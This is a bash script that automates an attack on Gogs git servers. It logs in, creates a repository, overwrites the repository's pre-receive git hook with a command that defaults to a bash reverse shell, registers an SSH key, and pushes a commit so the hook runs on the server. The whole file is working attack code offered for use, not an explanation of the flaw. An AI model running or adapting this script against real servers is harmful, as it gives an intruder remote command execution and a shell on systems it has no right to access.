#!/bin/bash
SCRIPTDIR=$(dirname "${BASH_SOURCE[0]}")


run_gogs_githook_exploit() {
    if [[ -z $target_url ]]; then
        echo "Target URL not set"
        return 1
    else
        echo "Target URL is set to $target_url"
    fi
    if [[ -z $cmd ]]; then
        cmd=$(get_bash_reverse_shell)
    fi    
    if [[ -z $repo_name ]]; then
        repo_name="test"
        echo "Repository name not set, using default: $repo_name"
    fi
    login_gogs
    create_gogs_repository "$repo_name"
    set_gogs_git_hook
    create_ssh_keys
    set_gogs_ssh_key
    run_git_hook_exploit
}

run_git_hook_exploit() {
    if [[ -d $repo_name ]]; then
        rm -rf $repo_name
    fi
    if [[ -z $git_ssh_username ]]; then
        git_ssh_username="git"
        echo "Git SSH username not set, using default: $git_ssh_username"
    fi
    if [[ -z $git_ssh_port ]]; then
        git_ssh_port=22
        echo "Git SSH port not set, using default: $git_ssh_port"
    fi
    if [[ -z $identity ]]; then
        echo "Identity file not set"
        return 1
    fi
    GIT_SSH_COMMAND="ssh -i $identity -o IdentitiesOnly=yes"
    GIT_SSH_COMMAND="$GIT_SSH_COMMAND" git clone ssh://$git_ssh_username@$ip:$git_ssh_port/$username/$repo_name.git
    if [[ ! -d $repo_name ]]; then
        echo "Failed to clone repository"
        exit 1
    fi
    pushd $repo_name || return 1
    random_file="test$RANDOM.md"
    if [[ ! -f $random_file ]]; then
        echo "test" > $random_file    
    fi
    GIT_SSH_COMMAND="ssh -i ../$identity -o IdentitiesOnly=yes"
    git add $random_file
    git commit -m "Add $random_file"
    GIT_SSH_COMMAND="$GIT_SSH_COMMAND" git push
    popd || return 1
}

login_gogs() {
    if [[ -z $target_url ]]; then
        echo "Target URL not set"
        return 1
    fi
    if [[ -z $username ]] || [[ -z $password ]]; then
        echo "Username or password not set"
        return 1
    fi
    if [[ -z $cookie_jar ]]; then
        cookie_jar="gogs-cookie.txt"
    fi
    echo "Logging in to Gogs at $target_url"
    response=$(curl -s -L -b $cookie_jar -c $cookie_jar "$target_url/user/login" $proxy_option)
    if [[ "$response" == *"Dashboard"* ]]; then
        echo "Already logged in to Gogs at $target_url"
        return 0
    fi
    hidden_inputs=$(get_post_hidden_inputs "$target_url/user/login")
    if [[ -z "$hidden_inputs" ]]; then
        echo "Failed to get hidden inputs from login page"
        return 1
    fi
    response=$(curl -s -L -b $cookie_jar -c $cookie_jar "$target_url/user/login" $proxy_option \
        -d "$hidden_inputs" \
        -d "user_name=$(urlencode $username)" \
        -d "password=$(urlencode $password)")
    if [[ -z "$response" ]]; then
        echo "Failed to get response from login page"
        return 1
    fi

}

create_gogs_repository() {
    hidden_inputs=$(get_post_hidden_inputs "$target_url/repo/create" 2)
    if [[ -z "$hidden_inputs" ]]; then
        echo "Failed to get hidden inputs from create repository page"
        return 1
    fi
    echo "$hidden_inputs"
    if [[ -n $1 ]]; then
        repo_name=$1
    fi
    if [[ -z $repo_name ]]; then
        echo "Repository name not set"
        return 1
    fi
    response=$(curl -s -L -b $cookie_jar -c $cookie_jar "$target_url/repo/create" $proxy_option \
        -d "$hidden_inputs" \
        -d "repo_name=$(urlencode $repo_name)" )
    if [[ -z "$response" ]]; then
        echo "Failed to get response from create repository page"
        return 1
    elif [[ "$response" == *"Repository name has already been taken"* ]]; then
        echo "Repository name has already been taken"
        echo "Assume repository already exists, skipping creation"
    elif [[ "$response" == *"Clone this repository"* ]]; then
        echo "Repository created successfully"
    fi
}

set_gogs_git_hook() {
    if [[ -z $git_hook_name ]]; then
        git_hook_name="pre-receive"
        echo "Git hook name not set, using default: $git_hook_name"
    fi
    local url="$target_url/$username/$repo_name/settings/hooks/git/$git_hook_name"
    hidden_inputs=$(get_post_hidden_inputs "$url" 4)
    if [[ -z "$hidden_inputs" ]]; then
        echo "Failed to get hidden inputs from git hook page"
        return 1
    fi
    echo "$hidden_inputs"
    response=$(curl -s -L -b $cookie_jar -c $cookie_jar "$url" $proxy_option)
    local content=$(echo "$response" | awk "/<textarea/,/<\/textarea>/" | sed 's/<textarea[^>]*>//' | sed 's/<\/textarea>//')
    content="$(unescape_html "$content")"
    if [[ -z "$cmd" ]]; then
        cmd=$(get_bash_reverse_shell)        
    fi
    if echo "$content" | grep -q "$cmd"; then
        echo "Command already present in git hook, skipping update"
        return 0
    fi
    content="#!/bin/sh"
    content+=$'\n'
    content+="$cmd"
    echo "$content"    
    response=$(curl -s -L -b $cookie_jar -c $cookie_jar "$url" $proxy_option \
        -d "$hidden_inputs" \
        -d "content=$(urlencode "$content")" )
    if [[ -z "$response" ]]; then
        echo "Failed to get response from git hook page"
        return 1
    fi
    if [[ $(unescape_html "$response") == *"$cmd"* ]]; then
        echo "Git hook updated successfully"
    else
        echo "Failed to update git hook"
        return 1
    fi
}

set_gogs_ssh_key() {
    if [[ ! -f id_ed25519.pub ]]; then
        echo "Public key file id_ed25519.pub not found"
        return 1
    fi
    hidden_inputs=$(get_post_hidden_inputs "$target_url/user/settings/ssh" 2)
    if [[ -z "$hidden_inputs" ]]; then
        echo "Failed to get hidden inputs from SSH keys page"
        return 1
    fi
    local key_content=$(cat id_ed25519.pub)
    response=$(curl -s -L -b $cookie_jar -c $cookie_jar "$target_url/user/settings/ssh" $proxy_option \
        -d "$hidden_inputs" \
        -d "title=$(urlencode "My SSH Key")" \
        -d "content=$(urlencode "$key_content")" )
    if [[ -z "$response" ]]; then
        echo "Failed to get response from SSH keys page"
        return 1
    elif [[ "$response" == *"negative message"* ]]; then
        echo "$response" | grep -A5 "negative message"
        return 1        
    fi

}

configure_git_config() {

    if [[ -z $target_git_user ]]; then
        target_git_user="git"
        echo "Using default git user: $target_git_user"
    fi
    local config="
Host $target_hostname
    Hostname $target_hostname
    User $target_git_user
    IdentityFile $PWD/$identity
    IdentitiesOnly yes
"
    echo "$config"
    if grep -q "Host $target_hostname" ~/.ssh/config; then
        echo "Host $target_hostname already exists in ~/.ssh/config"
        return 0
    fi
    if [[ ! -z $write_gitconfig ]] && [[ $write_gitconfig == "true" ]]; then
        echo "$config" >> ~/.ssh/config
    else
        echo "Not writing git config to ~/.ssh/config. Assume testing only"
        echo "$config"
    fi
}
